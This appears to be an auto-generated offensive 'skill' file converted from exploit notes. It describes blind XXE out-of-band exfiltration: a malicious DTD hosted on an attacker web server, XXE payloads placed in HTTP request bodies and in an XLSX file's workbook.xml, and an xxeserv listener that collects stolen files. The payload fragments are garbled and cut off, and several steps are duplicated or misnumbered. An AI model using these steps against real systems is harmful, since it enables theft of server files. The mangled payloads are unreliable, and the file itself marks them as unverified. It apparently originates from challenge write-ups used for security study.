---
id: challenge-blind-xxe-5c6280
name: blind xxe
description: We need to prepare the dtd file (named "exploit.dtd" here) to retrieve the target file. Replace the ip address with your own. Then host it on web server.
category: pwn
triggers: [blind xxe, general, unknown, blind, xxe]
tools: [python, file, git]
artifacts: [.xml, .log]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-513df20a66d8
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# blind xxe

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-513df20a66d8.json` (`TECH-5B94C12CC32F1B98`)
**Source validation:** `imported`

## When to use

- blind xxe
- general
- Unknown

## Steps

### 1. 1. Create a Malicious DTD

We need to prepare the dtd file (named "exploit.dtd" here) to retrieve the target file. Replace the ip address with your own. Then host it on web server. Documented artifact: "> %eval; %exfiltrate;

### 2. 1. Create a Malicious DTD (command 2)

We need to prepare the dtd file (named "exploit.dtd" here) to retrieve the target file. Replace the ip address with your own. Then host it on web server.

```bash
sudo python3 -m http.server 80
```

### 3. 2. Insert XXE

In http request body, insert the following XXE payload. Same as above DTD, replace the ip address with your own Now send request. We might retrieve the local file of the target system via web server. Documented artifact: %xxe;]>

### 4. Data Exfiltration via Out-Of-Band (Error-based)

If the website shows error messages when performing XXE, we can use the following malicious DTD. For the rest, please refer to the section above. Documented artifact: "> %eval; %exfil;

**Expected:** shows error messages when performing XXE, we can use the following malicious DTD.

### 5. 2. Extract the XLSX File

We should get files such as “.xml”.

```bash
7z -oXXE xxe.xlsx
cd XXE
```

### 6. 3. Add Blind XXE Payload in the XML File.

Insert the following payload into the xl/workbook.xml. Replace the “{target_ip}” with your local ip address. Documented artifact: %asd;%c;]> &rrr;

### 7. 5. Create XXE inside a DTD File

Create “xxe.dtd”. Replace “{target_ip}” with your local ip address. Documented artifact: ">

### 8. 6. Start a local server

Serve the DTD file using xxeserv. In another terminal, start a web server in the directory where “xxe.dtd” located. Now upload “xxe.xlsx” file in the website. We should get the content of the desired file.

```bash
git clone https://github.com/staaldraad/xxeserv.git
cd xxeserv
go mod init xxeftp.go
go build
go run xxeftp.go -o files.log -p 2121 -w -wd public -wp 8000
```

### 9. 6. Start a local server (command 2)

Serve the DTD file using xxeserv. In another terminal, start a web server in the directory where “xxe.dtd” located. Now upload “xxe.xlsx” file in the website. We should get the content of the desired file.

```bash
sudo python3 -m http.server 80
```

## Placeholders to review

`XXE`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
